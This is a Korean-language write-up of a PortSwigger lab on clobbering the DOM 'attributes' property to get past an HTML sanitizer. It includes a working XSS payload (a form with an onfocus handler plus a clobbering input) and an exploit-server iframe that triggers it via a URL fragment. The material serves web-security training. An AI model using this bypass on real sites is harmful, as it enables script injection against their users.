# DOM 속성을 clobbering해서 HTML 필터 우회하기

- 원문: [Lab](https://portswigger.net/web-security/dom-based/dom-clobbering/lab-dom-clobbering-attributes-to-bypass-html-filters)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

HTML 필터(DOMPurify 등)를 DOM 속성 clobbering으로 우회해 XSS.

## 풀이

필터 라이브러리가 `attributes` 프로퍼티를 이용해 속성을 걸러낸다. 그런데 `attributes` 자체를 clobbering하면 `length`가 undefined가 되어 필터가 무력화되고, 원하는 속성을 form 요소에 주입할 수 있다.

1. 블로그 글에 댓글로 다음 HTML을 올린다(`onfocus`로 `print()` 밀반입):

```html
<form id=x tabindex=0 onfocus=print()><input id=attributes>
```

2. 익스플로잇 서버 body에 iframe을 추가해 500ms 뒤 `#x` 프래그먼트를 붙인다:

```html
<iframe src=https://YOUR-LAB-ID.web-security-academy.net/post?postId=3 onload="setTimeout(()=>this.src=this.src+'#x',500)">
```

3. 전달하면 페이지 로드 후 `#x`로 인해 `id=x` 요소(우리 form)에 포커스가 가고 `onfocus`의 `print()`가 실행된다. 지연은 주입 댓글이 먼저 로드되게 하기 위함이다.

## 포인트

- `<input id=attributes>`로 form의 `attributes` 프로퍼티를 clobbering → 필터의 `attributes.length` 참조가 깨져 속성 검사가 무력화.
- 프래그먼트(`#x`)로 해당 요소에 포커스를 강제해 `onfocus` 핸들러를 트리거.
